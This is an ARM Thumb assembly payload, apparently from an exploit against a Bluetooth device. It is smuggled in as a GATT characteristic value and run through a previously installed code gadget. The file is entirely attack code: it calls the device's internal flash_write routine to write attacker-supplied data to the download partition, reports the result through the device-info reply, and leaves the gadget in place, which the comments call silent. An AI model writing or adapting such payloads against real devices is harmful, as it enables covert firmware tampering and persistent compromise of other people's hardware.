.syntax unified
.thumb
.thumb_func
.global _start

/* One silent download-partition data write, Thumb entry (live layout).
 *
 * Entered from the gadget with r3 = the GATT value pointer (odd; the
 * host prefix "e0 00 00" makes value-1 decode as a Thumb branch to
 * value+3 == this routine).  The routine therefore runs 2 (mod 4) off
 * its link address, so no literal pools: every constant is built from
 * movs/lsls/adds.  The host appends {u32 flash_addr, u16 len} then the
 * data; the builder patches the "adds r4, #0" below with the header's
 * offset from the value pointer (3-byte prefix + routine length).
 *
 * Calls flash_write(addr, src, len) at 0xCCA9D and stores the return
 * code at 0x405E14 (inside the device-info reply source).  Silent; the
 * gadget stays installed.
 */
_start:
    push    {r4, r5, r6, r7, lr}
    adds    r4, r3, #0             /* r4 = value pointer             */
    adds    r4, #0                 /* patched: header offset         */
    ldr     r0, [r4]                /* flash address                  */
    ldrh    r2, [r4, #4]            /* length                         */
    adds    r1, r4, #6              /* source data                    */
    movs    r5, #0x0C
    lsls    r5, r5, #8
    adds    r5, #0xCA
    lsls    r5, r5, #8
    adds    r5, #0x9D               /* r5 = 0x00CCA9D                 */
    blx     r5                      /* flash_write(addr, src, len)    */
    movs    r4, #0x40
    lsls    r4, r4, #8
    adds    r4, #0x5E
    lsls    r4, r4, #8
    adds    r4, #0x14               /* r4 = 0x00405E14                */
    str     r0, [r4]                /* marker[4:8] = return code      */
    pop     {r4, r5, r6, r7, pc}
hdr:
    /* Host appends: u32 flash address, u16 length, then the data. */
